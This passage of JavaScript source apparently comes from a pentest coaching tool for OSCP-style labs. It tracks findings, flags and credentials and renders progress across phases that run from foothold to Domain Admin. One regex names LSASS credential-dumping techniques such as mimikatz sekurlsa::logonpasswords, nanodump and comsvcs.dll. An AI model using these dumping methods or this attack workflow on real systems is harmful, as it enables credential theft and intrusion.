      var fromHost2 = (fromTgtObj2 && fromTgtObj2.hostname) || ((OBOL.store.targetIdentity && OBOL.store.targetIdentity(swFromIp2)) || {}).hostname || '';
      var toHost2 = (toTgtObj2 && toTgtObj2.hostname) || ((OBOL.store.targetIdentity && OBOL.store.targetIdentity(bestIp)) || {}).hostname || '';
      var swNotice2 = {
        fromIp: swFromIp2,
        fromHost: fromHost2,
        toIp: bestIp,
        toHost: toHost2,
        reason: hasUnownedRoutedTarget ? 'tunnel-route' : 'sweep-complete',
        at: Date.now()
      };
      _autoFocusSwitchNotice = swNotice2;
      OBOL.store.update(function (e) {
        e.ui = e.ui || {};
        e.ui.autoFocusedAfterSweep = bestIp;
        e.ui.lastAutoFocusSwitch = swNotice2;
      }, 'ui');
    } else {
      OBOL.store.update(function (e) {
        e.ui = e.ui || {};
        e.ui.autoFocusedAfterSweep = bestIp;
        clearForeignMethodStepPins(e, bestIp);
      }, 'ui');
    }
    if (OBOL.store.setActiveTarget) OBOL.store.setActiveTarget(bestIp);
    if (!opts.quiet && U && U.toast) {
      U.toast((hasUnownedRoutedTarget ? 'Pivot tunnel established' : 'Opening sweep complete') + ' - focusing Cockpit on ' + bestIp);
    }
    return bestIp;
  }

  OBOL.coach = {
    selectValidation: function () { nsSel = { id: null, idx: 0, locus: null, userLocus: false, userCmd: false, batchSelected: false, individualCredFocus: null, individualCredTarget: null }; },
    compute: computeCoach,
    rankFor: rankFor,
    topMove: function () { return computeCoach().onFlow[0] || null; },
    topMoveFor: function (facts) { return rankFor(facts).onFlow[0] || null; },
    prepBlock: prepBlock,
    pasteSummary: pasteSummary,
    maybeAutoFocusAfterSweep: maybeAutoFocusAfterSweep,
    computeSweepScope: computeSweepScope,
    computeMassCredSweep: computeMassCredSweep,
  };

  // ── Positive feedback on paste ───────────────────────────────────────────────────────────────
  // After a paste mints facts, the old feedback was a 2-second toast ("Minted 9 facts, recomputing")
  // and a silent re-render, so for this audience it read as "nothing happened" even when the engine
  // learned plenty. pasteSummary turns the recognized facts into a plain-language, value-aware line of
  // what obol LEARNED (the flag captured, the credential validated, the writable groups found) plus the
  // next move it unlocked, so the tool visibly says what it did. Presentation only, no new facts.
  // _pasteFlash carries that summary across the ingest-triggered re-render (the toast element is wiped);
  // render() emits it once at the top of the coach, then clears it.
  var _pasteFlash = null;
  var _dismissedOutcomes = {};
  var _seenOutcomeToast = {};
  var _expandedOutcomes = {};
  var _outcomeToastTimer = 0;

  function outcomeTone(kind) {
    if (kind === 'success') return 'ok';
    if (kind === 'rejected' || kind === 'authorization-denied' || kind === 'environment-error' || kind === 'parser-error') return 'err';
    return 'warn';
  }

  function renderCompactOutcomeWidget(latestOutcome, outcomeId, fallbackTarget, opts) {
    var o = (latestOutcome && latestOutcome.outcome) || {};
    var oKind = o.kind || 'unknown';
    var oStatus = o.status || 'unresolved';
    var tone = outcomeTone(oKind);
    var c = o.context || {};
    var ctxLine = [c.target || fallbackTarget, c.principal, c.service, c.locus].filter(Boolean).join(' / ');
    var obs = o.observed || [];
    var obsCount = obs.length;
    var hasErrorFixes = !!(o.errorFixes && o.errorFixes.length > 0);
    var errToTopBlocker = {
      'err-clock-skew': 'blocker.clock_skew',
      'err-host-down': 'blocker.host_down',
      'err-spn-ip': 'blocker.kerberos_spn',
      'err-no-tty': 'blocker.no_tty'
    };
    var liveTopDocs = (hasErrorFixes && OBOL.store && OBOL.store.factSet) ? nsLiveDoctors(OBOL.store.factSet()) : [];
    var liveTopKinds = {};
    liveTopDocs.forEach(function (ld) { if (ld && ld.factKind) liveTopKinds[ld.factKind] = true; });
    var allErrorFixesInTopBanner = hasErrorFixes && o.errorFixes.every(function (ef) {
      var bk = ef && errToTopBlocker[ef.id];
      return !!(bk && (liveTopKinds[bk] || (ef.id === 'err-spn-ip' && liveTopKinds['blocker.name_resolution'])));
    });
    var autoExpandDiag = hasErrorFixes && !allErrorFixesInTopBanner && oKind !== 'success' && oKind !== 'duplicate';
    var isExpanded = _expandedOutcomes[outcomeId] === undefined ? autoExpandDiag : !!_expandedOutcomes[outcomeId];
    var isFreshToast = !isExpanded && !_seenOutcomeToast[outcomeId] && !!(latestOutcome.at && (Date.now() - latestOutcome.at < 8000));
    var pillTitle = o.title || 'Latest recorded outcome';

    var routing = o.routing || {};
    var forced = routing.mode === 'forced'
      ? ('<div class="ev-hint outcome-routing">Filed to: ' + esc(routing.target)
        + (routing.sourceTargets && routing.sourceTargets.length ? ' (output named: ' + routing.sourceTargets.map(esc).join(', ') + ')' : '') + '</div>')
      : '';
    var diagHtml = '';
    if (o.errorFixes && o.errorFixes.length) {
      diagHtml += '<div class="outcome-triage-list">' + o.errorFixes.map(function (ef) {
        return '<div class="outcome-triage-card outcome-triage-err">'
          + '<div class="ot-head"><span class="ot-badge ot-badge-err">Error Diagnosis</span> <strong>' + esc(ef.title) + '</strong></div>'
          + '<p class="ot-why">' + esc(ef.why) + '</p>'
          + (ef.fixCmd ? '<div class="ot-cmd"><code>' + esc(ef.fixCmd) + '</code><button type="button" class="btn-copy" data-copy="' + U.attr(ef.fixCmd) + '">Copy Fix</button></div>' : '')
          + '</div>';
      }).join('') + '</div>';
    }
    if (o.baselines && o.baselines.length) {
      diagHtml += '<div class="outcome-triage-list">' + o.baselines.map(function (bl) {
        return '<div class="outcome-triage-card outcome-triage-base">'
          + '<div class="ot-head"><span class="ot-badge ot-badge-base">' + esc(bl.verdict || 'Benign Baseline') + '</span> <strong>' + esc(bl.title) + '</strong></div>'
          + '<p class="ot-why">' + esc(bl.detail) + '</p>'
          + '<p class="ot-next"><strong>Next Step:</strong> ' + esc(bl.next) + '</p>'
          + '</div>';
      }).join('') + '</div>';
    }
    var summaryHtml = (!obsCount && o.summary)
      ? ('<p class="coach-outcome-summary">' + esc(o.summary) + '</p>')
      : '';
    var obsHtml = obsCount
      ? ('<ul class="outcome-observed coach-outcome-list">' + obs.map(function (m) {
          var obsText = String(m).replace(/^Observed:\s*/i, '');
          if (obsText) obsText = obsText.charAt(0).toUpperCase() + obsText.slice(1);
          return '<li>' + esc(obsText) + '</li>';
        }).join('') + '</ul>')
      : '';
    var topActObj = opts && opts.topAction;
    var topActReqs = topActObj ? ((topActObj.requires_all || []).concat(topActObj.requires_any || [])) : [];
    var topIsVulnCredExploit = !!(topActObj && topActReqs.some(function (k) { return /^vuln\./.test(k); })
      && topActReqs.some(function (k) { return /^credential\./.test(k); })
      && Array.isArray(topActObj.produces) && topActObj.produces.some(function (k) { return /^(?:foothold\.|access\.)/.test(k); }));
    var suppressValidatePrompt = !!(opts && (opts.suppressValidatePrompt || opts.topActionId === 'validate-credential' || opts.topActionId === 'validate-web-panel' || topIsVulnCredExploit));
    var credPromptHtml = (OBOL.credbar && OBOL.credbar.prompt)
      ? OBOL.credbar.prompt((o.context && o.context.target) || fallbackTarget, { suppressValidatePrompt: suppressValidatePrompt, topActionId: (opts && opts.topActionId) || '', topAction: topActObj || null })
      : '';

    return '<div class="coach-flash coach-outcome-widget' + (isFreshToast ? ' is-toast' : '') + (isExpanded ? ' is-expanded' : '') + ' outcome-tone-' + esc(tone) + '" data-receipt-id="' + esc(outcomeId) + '">'
      + '<div class="coach-outcome-drawer" id="coach-outcome-drawer">'
      + '<div class="coach-outcome-drawer-head">'
      + '<span class="coach-outcome-kicker">' + esc(ctxLine || 'Latest Paste') + '</span>'
      + '<a href="#/history" class="coach-outcome-loglink">Run Log →</a>'
      + '</div>'
      + '<div class="coach-outcome-body">' + forced + summaryHtml + obsHtml + diagHtml + '</div>'
      + '</div>'
      + (credPromptHtml ? ('<div class="coach-outcome-credbar">' + credPromptHtml + '</div>') : '')
      + '<div class="coach-outcome-pillbar">'
      + '<button type="button" class="coach-outcome-pill" data-outcome="' + esc(oKind) + '" data-outcome-status="' + esc(oStatus) + '" aria-expanded="' + (isExpanded ? 'true' : 'false') + '" aria-controls="coach-outcome-drawer" title="Click to expand or collapse latest outcome details">'
      + '<span class="coach-outcome-dot" aria-hidden="true"></span>'
      + '<span class="coach-outcome-pill-t">' + esc(pillTitle) + '</span>'
      + (obsCount > 0 ? ('<span class="coach-outcome-count">+' + obsCount + '</span>') : '')
      + '<span class="coach-outcome-chev" aria-hidden="true">' + (isExpanded ? '▾' : '▴') + '</span>'
      + '</button>'
      + '<button type="button" class="coach-flash-x" title="Dismiss outcome" aria-label="Dismiss">×</button>'
      + '</div>'
      + '</div>';
  }
  // Rank a fact kind by how much the operator cares to hear it announced (0 = loudest).
  function flashRank(k) {
    if (/^objective\.(root_flag|local_flag|flag)$/.test(k)) return 0;
    if (k === 'objective.flag_located') return 1;
    if (/^access\.(admin|system|root)$/.test(k)) return 2;
    if (k === 'loot.ntds' || /^hash\.(krbtgt|ntlm|asrep|tgs)$/.test(k)) return 3;
    if (/^credential\.(validated|available)$/.test(k)) return 4;
    if (/^(ad\.acl_lead|ad\.control_paths|ad\.attack_paths|ad\.group_joined|loot\.)/.test(k)) return 5;
    if (/^foothold\.|^access\.shell$/.test(k)) return 6;
    if (/^(ad\.user_list|ad\.domain_known|ad\.dc_candidate|ad\.anonymous_bind|smb\.null_session|smb\.guest_session)/.test(k)) return 7;
    if (/^(host\.|ad\.base_dn)/.test(k)) return 8;
    if (/^(service\.|port:|ports\.)/.test(k)) return 10;
    return 9;
  }
  // A short, value-aware phrase for one newly learned fact. Reads the fact's own value, never invents.
  function flashPhrase(f) {
    var k = String(f.kind || ''), v = f.value || {};
    var who = v.user || v.username || v.account || '';
    if (k === 'objective.root_flag') return 'Captured the root flag';
    if (k === 'objective.local_flag') return 'Captured the user flag';
    if (k === 'objective.flag') return 'Captured a flag';
    if (k === 'objective.flag_located') return 'Located the ' + (v.slot === 'root' ? 'root' : (v.slot === 'local' ? 'user' : '')) + ' flag' + (v.path ? (' at ' + v.path) : '');
    if (k === 'access.admin' || k === 'access.system' || k === 'access.root') return 'Gained administrative access';
    if (k === 'loot.ntds') return 'Dumped the NTDS (every domain hash)';
    if (k === 'hash.krbtgt') return 'Recovered the krbtgt hash (golden-ticket key)';
    if (k === 'hash.ntlm') return 'Recovered an NTLM hash' + (who ? (' for ' + who) : '');
    if (k === 'hash.asrep') return 'Captured an AS-REP roastable hash' + (who ? (' for ' + who) : '');
    if (k === 'hash.tgs') return 'Captured a Kerberoast hash' + (who ? (' for ' + who) : '');
    if (k === 'credential.validated') return 'Validated the credential' + (who ? (' for ' + who) : '') + ' (it works here)';
    if (k === 'credential.available') return 'Recovered credential material' + (who ? (' for ' + who) : '') + ' (authentication untested)';
    if (k === 'ad.acl_lead') {
      var tg = (v.targets || []).slice(0, 3);
      return 'Found writable objects' + (tg.length ? (': ' + tg.join(', ') + ((v.targets || []).length > tg.length ? (', +' + ((v.targets || []).length - tg.length) + ' more') : '')) : '');
    }
    if (k === 'ad.control_paths') return 'Gained a control path' + ((v.rights || []).length ? (' (' + (v.rights || []).join(', ') + ')') : '');
    if (k === 'ad.attack_paths') return 'Mapped an attack path to Domain Admin';
    if (k === 'ad.group_joined') return 'Joined the group ' + (v.group || '(a group)');
    if (k === 'ad.user_list') return 'Enumerated the domain user list' + (v.count ? (' (' + v.count + ' users)') : '');
    if (k === 'ad.domain_known') return 'Confirmed the domain ' + (v.name || v.domain || '');
    if (k === 'ad.dc_candidate') return 'Identified the domain controller';
    if (k === 'ad.anonymous_bind') return 'Confirmed an anonymous LDAP bind';
    if (k === 'ad.base_dn') return 'Derived the LDAP base DN';
    if (k === 'smb.null_session') return 'Confirmed an anonymous (null) SMB session';
    if (k === 'smb.guest_session') return 'Confirmed guest SMB access';
    if (/^foothold\.|^access\.shell$/.test(k)) return 'Landed a foothold on the target';
    if (k === 'blocker.acl_reauth') return 'Hit an access-denied wall on the ACL write (the fix is below: re-authenticate)';
    if (k === 'blocker.winrm_upload') return 'Evil-WinRM upload failed and dropped the session (use HTTP iwr transfer instead)';
    if (/^blocker\./.test(k)) { try { return 'Hit a known wall: ' + (OBOL.pack.friendly(k) || 'see the fix below'); } catch (e) { return 'Hit a known wall (see the fix below)'; } }
    if (k === 'host.hostname') return 'Learned the hostname ' + (v.name || v.hostname || '');
    // generic fallback: the friendly noun phrase for the kind, Title Cased
    try { if (OBOL.pack && OBOL.pack.friendly) return U.titleCase(OBOL.pack.friendly(k) || k.replace(/[._]/g, ' ')); } catch (e) {}
    return k.replace(/[._]/g, ' ');
  }
  // Build the summary object from the recognized facts of a paste. Dedup by kind (one line per kind,
  // keeping the richest value), rank, take the top few. Returns null when there is nothing worth saying.
  function pasteSummary(facts) {
    if (!facts || !facts.length) return null;
    var byKind = {};
    facts.forEach(function (f) {
      var k = f.kind; if (!k) return;
      // keep the value with the most targets/richest, else the first
      if (!byKind[k]) byKind[k] = f;
      else {
        var a = (byKind[k].value && (byKind[k].value.targets || []).length) || 0;
        var b = (f.value && (f.value.targets || []).length) || 0;
        if (b > a) byKind[k] = f;
      }
    });
    var uniq = Object.keys(byKind).map(function (k) { return byKind[k]; });
    uniq.sort(function (a, b) { return flashRank(a.kind) - flashRank(b.kind); });
    var top = uniq.slice(0, 4).map(flashPhrase).filter(Boolean);
    if (!top.length) return null;
    var extra = uniq.length - top.length;
    var next = '';
    try { var m = computeCoach().onFlow[0]; next = m ? m.title : ''; } catch (e) {}
    return { phrases: top, extra: extra > 0 ? extra : 0, total: facts.length, next: next };
  }

  function renderCampaignProgression(facts, campaignId) {
    var state = (OBOL.phases && OBOL.phases.evaluateEngagementState) ? OBOL.phases.evaluateEngagementState(facts) : {};
    var track = (OBOL.CAMPAIGN_TRACKS || {})[campaignId];

    var steps = [
      { id: 'foothold', label: '1. Initial Foothold' },
      { id: 'enum', label: '2. Internal Enumeration' },
      { id: 'creds', label: '3. Credential Harvesting' },
      { id: 'lateral', label: '4. Lateral & Domain Admin' }
    ];

    if (track && track.phases) {
      steps = track.phases.map(function (ph, idx) {
        return { id: ph.id, label: (idx + 1) + '. ' + String(ph.name || '').replace(/^\d+\.\s*/, '') };
      });
    }

    var hasValidatedCred = !!(facts && typeof facts.has === 'function' && (facts.has('credential.validated') || facts.has('smb.authenticated') || facts.has('winrm.authenticated') || facts.has('ssh.authenticated') || facts.has('ldap.authenticated') || facts.has('rdp.authenticated')));
    var domainUserCounts = state.credTier === 'domain_user' && (state.accessLevel !== 'none' || hasValidatedCred);
    var activeIdx = 0;
    if (campaignId === 'ad-chain') {
      if (state.accessLevel === 'system' || state.credTier === 'admin_cred') activeIdx = 3;
      else if (state.adPosture === 'paths_mapped' || state.adPosture === 'dcsync_ready') activeIdx = 2;
      else if (state.credTier === 'crackable_hash' || domainUserCounts) activeIdx = 1;
      else activeIdx = 0;
    } else {
      if (state.accessLevel === 'system') activeIdx = 3;
      else if (state.credTier === 'admin_cred' || domainUserCounts || state.credTier === 'crackable_hash') activeIdx = 2;
      else if (state.accessLevel === 'foothold' || state.adPosture === 'users_known' || state.adPosture === 'dc_identified') activeIdx = 1;
      else activeIdx = 0;
    }

    var html = '<div class="campaign-progression-bar" role="navigation" aria-label="Campaign phase progression">';
    html += '<div class="campaign-prog-track">';
    steps.forEach(function (step, i) {
      var cls = 'campaign-step';
      var stateIcon = '';
      var displayLabel = String(step.label || '');
      if (i < activeIdx) {
        cls += ' done';
        stateIcon = '<span class="step-check">' + OBOL.ic('check') + '</span> ';
      } else if (i === activeIdx) {
        cls += ' active';
        stateIcon = '<span class="step-dot">●</span> ';
      } else {
        cls += ' pending';
        stateIcon = '<span class="step-num">' + (i + 1) + '</span> ';
        displayLabel = displayLabel.replace(/^\d+\.\s*/, '');
      }
      html += '<div class="' + cls + '">'
        + '<span class="step-label">' + stateIcon + esc(displayLabel) + '</span>'
        + '</div>';
      if (i < steps.length - 1) {
        html += '<span class="campaign-step-arrow" aria-hidden="true">→</span>';
      }
    });
    html += '</div></div>';
    return html;
  }

  function renderHeroScopeLens(lens, hiddenBy) {
    var isAll = lens === 'all';
    return '<div class="coach-hero-lens" role="group" aria-label="Syllabus scope filter">'
      + '<span class="hero-lens-label">Scope</span>'
      + '<button type="button" class="hero-lens-opt lens-opt' + (!isAll ? ' on' : '') + '" data-lens="oscp+" aria-pressed="' + (!isAll ? 'true' : 'false') + '" title="OSCP / PEN-200 scope (hides only legacy infrastructure CVEs)">OSCP</button>'
      + '<button type="button" class="hero-lens-opt lens-opt' + (isAll ? ' on' : '') + '" data-lens="all" aria-pressed="' + (isAll ? 'true' : 'false') + '" title="Full arsenal including legacy CVEs, SCCM, and WSUS">All</button>'
      + (hiddenBy ? '<span class="hero-lens-hint" title="' + hiddenBy + ' move' + (hiddenBy === 1 ? '' : 's') + ' above this level">(' + hiddenBy + ' hidden)</span>' : '')
      + '</div>';
  }

  function renderHeroTargetSelector(eng, activeIp) {
    var tgts = (eng && eng.targets) || [];
    var curParam = (eng && eng.params && eng.params.target) || '';
    var allTgts = tgts.slice();
    if (!allTgts.length && curParam) {
      allTgts.push({ ip: curParam });
    }
    if (!allTgts.length) return '';
    var html = '<div class="coach-hero-target">'
      + '<label class="ctx-pill ctx-target" title="Focus Cockpit on a specific target or view engagement-wide">'
      + '<span class="ctx-ic" aria-hidden="true">' + (OBOL.ic ? OBOL.ic('crosshair') : '') + '</span>'
      + '<span class="ctx-k">Target</span>'
      + '<select id="coach-target-select" class="coach-target-select" aria-label="Target Filter">'
      + '<option value=""' + (!activeIp ? ' selected' : '') + '>All Targets (' + allTgts.length + ')</option>';
    allTgts.forEach(function (t) {
      var ip = t.ip || t.id;
      var name = t.hostname ? (ip + ' (' + t.hostname + ')') : ip;
      html += '<option value="' + U.attr(ip) + '"' + (activeIp === ip ? ' selected' : '') + '>' + esc(name) + '</option>';
    });
    html += '</select></label>';
    if (allTgts.length > 1) {
      html += '<div class="coach-target-pills" role="tablist" aria-label="Quick Target Selection">';
      var allActive = !activeIp ? ' active' : '';
      html += '<button type="button" class="btn-target-pill' + allActive + '" data-tid="">All Targets (' + allTgts.length + ')</button>';
      allTgts.forEach(function (t) {
        var ip = t.ip || t.id;
        var name = t.hostname ? (ip + ' (' + t.hostname + ')') : ip;
        var isAct = (activeIp === ip) ? ' active' : '';
        var scope = 'host:' + ip;
        var hostPortsList = _hostOpenPorts(eng, ip);
        var hasDcPortOnHost = hostPortsList.some(function (p) { return p === 88 || p === 389 || p === 636 || p === 3268 || p === 3269 || p === 9389; });
        var isDc = false, isAdmin = false, isShell = false, isCreds = false;
        var credWho = [], credSvcs = [];
        ((eng && eng.facts) || []).forEach(function (f) {
          if (!f || f.state !== 'supported' || f.scope !== scope) return;
          var k = String(f.kind || '');
          var fv = f.value || {};
          if (k === 'port:88' || (k === 'ad.dc_candidate' && (hostPortsList.length === 0 || hasDcPortOnHost))) isDc = true;
          if (/^access\.(?:admin|system|root)$/.test(k)) isAdmin = true;
          else if (/^foothold\.|^access\.shell$/.test(k)) isShell = true;
          else if (k === 'credential.validated' || /^(?:smb|ldap|winrm|rdp|ssh|ftp|mssql|mysql|postgres)\.authenticated$/.test(k) || (k === 'credential.available' && f.source !== 'cross-host-reuse' && !fv.unvalidatedOnTarget && !(allTgts.length > 1 && (fv.method === 'briefing' || f.source === 'launch' || f.source === 'briefing' || f.source === 'params' || f.source === 'targets')))) {
            isCreds = true;
            var cu = fv.user || fv.username || fv.identity || '';
            if (cu && credWho.indexOf(cu) < 0) credWho.push(cu);
            var svcM = /^([a-z0-9]+)\.authenticated$/.exec(k);
            var cs = (svcM && svcM[1]) || fv.service || '';
            if (cs && credSvcs.indexOf(cs.toUpperCase()) < 0) credSvcs.push(cs.toUpperCase());
          }
        });
        var pCount = hostPortsList.length;
        var pillBadges = '';
        if (isDc) pillBadges += '<span class="pill-host-badge is-dc" title="Active Directory Domain Controller">DC</span>';
        if (isAdmin) pillBadges += '<span class="pill-host-badge is-admin" title="Local Admin / SYSTEM / root proven on this host">ADMIN</span>';
        else if (isShell) pillBadges += '<span class="pill-host-badge is-shell" title="Interactive foothold / shell proven on this host">SHELL</span>';
        else if (isCreds) {
          var credTip = 'Credential accepted on this host'
            + (credWho.length ? (': ' + credWho.join(', ')) : '')
            + (credSvcs.length ? (' via ' + credSvcs.join('/')) : '')
            + ' (non-admin access)';
          pillBadges += '<span class="pill-host-badge is-creds" title="' + U.attr(credTip) + '">CREDS</span>';
        }
        if (pCount > 0) pillBadges += '<span class="pill-host-badge is-ports">' + pCount + 'p</span>';
        else if (!isAdmin && !isShell && !isCreds) {
          var hasDegUnrecPill = ((eng && eng.facts) || []).some(function (df) {
            return df && df.state === 'supported' && df.scope === scope && df.kind === 'scan.nmap.degraded' && !(df.value && df.value.quickRecovered);
          });
          if (hasDegUnrecPill) {
            pillBadges += '<span class="pill-host-badge is-scan" title="Nmap --open omitted this host or returned 0 open ports; retry single-host scan without --open">0p · RETRY</span>';
          } else if (_hostHasPortScan(eng, ip, hostPortsList)) {
            if (_isUnreachedPivotHost(eng, ip)) {
              pillBadges += '<span class="pill-host-badge is-scan" title="0 open ports from current vantage (internal / behind pivot)">0p · PIVOT</span>';
            } else {
              pillBadges += '<span class="pill-host-badge is-scan" title="0 open ports recorded; retry port scan without --open">0p · RETRY</span>';
            }
          } else {
            pillBadges += '<span class="pill-host-badge is-scan">SCAN</span>';
          }
        }
        html += '<button type="button" class="btn-target-pill' + isAct + '" data-tid="' + esc(ip) + '"><span>' + esc(name) + '</span>' + pillBadges + '</button>';
      });
      html += '</div>';
    }
    html += '<button type="button" class="btn-ghost hero-portfw-fallback" data-open-portfw-drawer="1" title="Open Ports &amp; Firewall Drawer">Ports &amp; FW</button>';
    html += '</div>';
    return html;
  }

  function _resolveFlagSlotLabels(eng) {
    var prof = eng && eng.profile;
    var fc = (OBOL.profile && typeof OBOL.profile.resolveFlagConfig === 'function')
      ? OBOL.profile.resolveFlagConfig(prof)
      : null;
    var pc = (OBOL.profile && typeof OBOL.profile.resolveProofConfig === 'function')
      ? OBOL.profile.resolveProofConfig(prof)
      : null;
    var plat = (fc && fc.platform) || (prof && prof.platform) || '';
    var names = (fc && Array.isArray(fc.names)) ? fc.names : [];
    var isOffsecStyle = plat === 'oscp' || plat === 'pwk'
      || (names.indexOf('local.txt') >= 0 && names.indexOf('user.txt') === -1);
    return {
      localLabel: isOffsecStyle ? 'local.txt' : 'user.txt',
      rootLabel: isOffsecStyle ? 'proof.txt' : 'root.txt',
      proofRequired: !!(pc && pc.required),
      adSet: ((pc && pc.ad_set) || []).map(function (h) { return String(h || '').toLowerCase(); })
    };
  }

  function _resolveHostTitle(tObj, ip, hostFacts) {
    if (tObj && tObj.hostname) return String(tObj.hostname);
    if (ip && OBOL.store && typeof OBOL.store.targetIdentity === 'function') {
      var idn = OBOL.store.targetIdentity(ip);
      if (idn && idn.hostname) return String(idn.hostname);
    }
    if (hostFacts && typeof hostFacts.values === 'function') {
      var hv = hostFacts.values('host.hostname') || [];
      for (var i = 0; i < hv.length; i++) {
        var nm = hv[i] && (hv[i].hostname || hv[i].name || hv[i].value);
        if (nm) return String(nm);
      }
    }
    return '';
  }

  function _extractSlotDetails(hostFacts) {
    var rootVals = (hostFacts && hostFacts.values && hostFacts.values('objective.root_flag')) || [];
    var localVals = (hostFacts && hostFacts.values && hostFacts.values('objective.local_flag')) || [];
    var genericVals = (hostFacts && hostFacts.values && hostFacts.values('objective.flag')) || [];
    var proofVals = (hostFacts && hostFacts.values && hostFacts.values('proof.captured')) || [];
    function pickVal(arr) {
      for (var i = 0; i < arr.length; i++) {
        var v = arr[i] && (arr[i].flag || arr[i].value || arr[i].hash);
        if (v) return String(v);
      }
      return '';
    }
    function hasOnHost(arr, slotName) {
      for (var i = 0; i < arr.length; i++) {
        if (arr[i] && arr[i].on_host) return true;
      }
      for (var j = 0; j < proofVals.length; j++) {
        if (proofVals[j] && (!slotName || proofVals[j].slot === slotName) && proofVals[j].interactive_ok) return true;
      }
      return false;
    }
    var rawRoot = pickVal(rootVals);
    var rawLocal = pickVal(localVals) || pickVal(genericVals);
    var rootSwept = !rawRoot && !!(hostFacts && hostFacts.has && (hostFacts.has('host.system_flag_sweep_complete') || hostFacts.has('host.root_flag_sweep_complete')));
    var localSwept = !rawLocal && !!(hostFacts && hostFacts.has && (hostFacts.has('host.user_flag_sweep_empty') || hostFacts.has('host.system_flag_sweep_complete')));
    return {
      rawRoot: rawRoot,
      rawLocal: rawLocal,
      rootSwept: rootSwept,
      localSwept: localSwept,
      rootOnHost: rawRoot ? hasOnHost(rootVals, 'root') : false,
      localOnHost: rawLocal ? (hasOnHost(localVals, 'local') || hasOnHost(genericVals, '')) : false,
      rootDisplay: rawRoot || (rootSwept ? 'Verified N/A (sweep complete)' : ''),
      localDisplay: rawLocal || (localSwept ? 'Verified N/A (sweep complete)' : '')
    };
  }

  function hasHostScopedLsassDump(facts, tgtKey, eng) {
    if (!facts) return false;
    var tgt = String(tgtKey || (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '').trim();
    var tgtScope = tgt ? ('host:' + tgt) : '';
    if (facts.has && facts.has('loot.lsass')) return true;
    if (Array.isArray(facts.facts) && facts.facts.some(function (f) {
      var v = f && f.value;
      if (!f || f.state !== 'supported' || !v) return false;
      if (!(v.via === 'lsassy' || v.method === 'lsassy' || v.via === 'mimikatz' || v.via === 'pypykatz')) return false;
      if (!tgtScope) return true;
      return f.scope === tgtScope || f.scope === 'host:target' || (v.originHost && v.originHost === tgt);
    })) return true;
    var acts = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    return acts.some(function (a) {
      return a && (!tgt || !a.target || a.target === tgt)
        && !(a.outcome && /^(?:environment-error|parser-error|rejected|authorization-denied)$/.test(a.outcome.kind || ''))
        && /-M\s+(?:lsassy|nanodump|procdump|handlekatz)|sekurlsa::logonpasswords|comsvcs\.dll/i.test(String(a.command || a.dispatch || ''));
    });
  }

  function _isSingleTargetComplete(eng, tgtKey, hostFacts, tgts, unresolved) {
    if (!hostFacts || !hostFacts.has) return false;
    var doneIds = (OBOL.store && OBOL.store.doneIdsForTarget) ? OBOL.store.doneIdsForTarget(tgtKey, hostFacts, eng) : {};
    var hasRoot = hostFacts.has('objective.root_flag') || hostFacts.has('host.system_flag_sweep_complete') || hostFacts.has('host.root_flag_sweep_complete');
    var hasLocal = hostFacts.has('objective.local_flag') || hostFacts.has('objective.flag') || hostFacts.has('host.user_flag_sweep_empty') || hostFacts.has('host.system_flag_sweep_complete') || hostFacts.has('objective.root_flag')
      || !!(doneIds['flag-hunt-windows'] || doneIds['flag-hunt-linux']);
    if (!hasRoot || !hasLocal) return false;

    var tgtPrefix = (tgtKey || '').split('.').slice(0, 3).join('.');
    var isInternalPivotHost = /^10\.|^172\.(?:1[6-9]|2\d|3[01])\./.test(tgtKey || '') && !hostFacts.has('host.multihomed');
    var tgtDs = _hostDomainStatus(eng, tgtKey);
    var isDcHarvestTarget = !!(tgtDs.isDcMeta || hostFacts.has('ad.dc_candidate') || hostFacts.has('ad.domain_controller'));
    var tgtMetaObj = ((eng && eng.targets) || []).find(function (t) { return t && (t.ip || t.id) === tgtKey; }) || null;
    var tgtAdDom = '';
    (hostFacts.facts || []).forEach(function (hf) {
      if (tgtAdDom || !hf || hf.state !== 'supported' || !hf.value) return;
      if (hf.kind === 'ad.domain_known' || hf.kind === 'host.domain') {
        var dn = String(hf.value.domain || hf.value.name || '').trim().toLowerCase().replace(/\.$/, '');
        if (dn.indexOf('.') > 0 && dn !== 'workgroup') tgtAdDom = dn;
      }
    });
    if (!tgtAdDom && tgtMetaObj && tgtMetaObj.domain && String(tgtMetaObj.domain).indexOf('.') > 0 && String(tgtMetaObj.domain).toLowerCase() !== 'workgroup' && !tgtDs.isStandaloneMeta) {
      tgtAdDom = String(tgtMetaObj.domain).trim().toLowerCase().replace(/\.$/, '');
    }
    var tgtPivotPrefixes = [];
    (hostFacts.facts || []).forEach(function (pf) {
      if (!pf || pf.state !== 'supported' || !pf.value) return;
      if (/^(?:tunnel\.route|tunnel\.socks|pivot\.candidate|scan\.local\.routes|host\.multihomed)$/.test(pf.kind)) {
        var pSub = String(pf.value.subnet || pf.value.cidr || '').trim();
        var pm = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(pSub);
        if (pm && pm[1] && tgtPivotPrefixes.indexOf(pm[1]) < 0) tgtPivotPrefixes.push(pm[1]);
        if (Array.isArray(pf.value.subnets)) {
          pf.value.subnets.forEach(function (sn) {
            var sm = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(sn || ''));
            if (sm && sm[1] && tgtPivotPrefixes.indexOf(sm[1]) < 0) tgtPivotPrefixes.push(sm[1]);
          });
        }
      }
    });
    var anyUnresolvedLacksFoothold = unresolved.some(function (t) {
      var uIp = t && (t.ip || t.id);
      if (!uIp || !OBOL.store || !OBOL.store.factSetForTarget) return true;
      var uPrefix = uIp.split('.').slice(0, 3).join('.');
      if (isInternalPivotHost && uPrefix !== tgtPrefix) return false;
      var uf = OBOL.store.factSetForTarget(uIp);
      var uDs = _hostDomainStatus(eng, uIp);
      var uExplicitStandalone = Boolean(
        (t && t.role === 'standalone')
        || uDs.isStandaloneMeta
        || (uf && uf.has && (uf.has('foothold.linux') || uf.has('os.linux')) && !uDs.hasAdMeta && !uDs.isDcMeta)
      );
      if (uExplicitStandalone) return false;
      var pivRoute = (OBOL.store && typeof OBOL.store.pivotRouteForTarget === 'function') ? OBOL.store.pivotRouteForTarget(uIp) : null;
      var inActivePivotScope = Boolean(
        (isInternalPivotHost && uPrefix === tgtPrefix)
        || tgtPivotPrefixes.indexOf(uPrefix) >= 0
        || (pivRoute && pivRoute.pivotHost === tgtKey)
      );
      var uAdDom = '';
      if (uf && Array.isArray(uf.facts)) {
        uf.facts.forEach(function (af) {
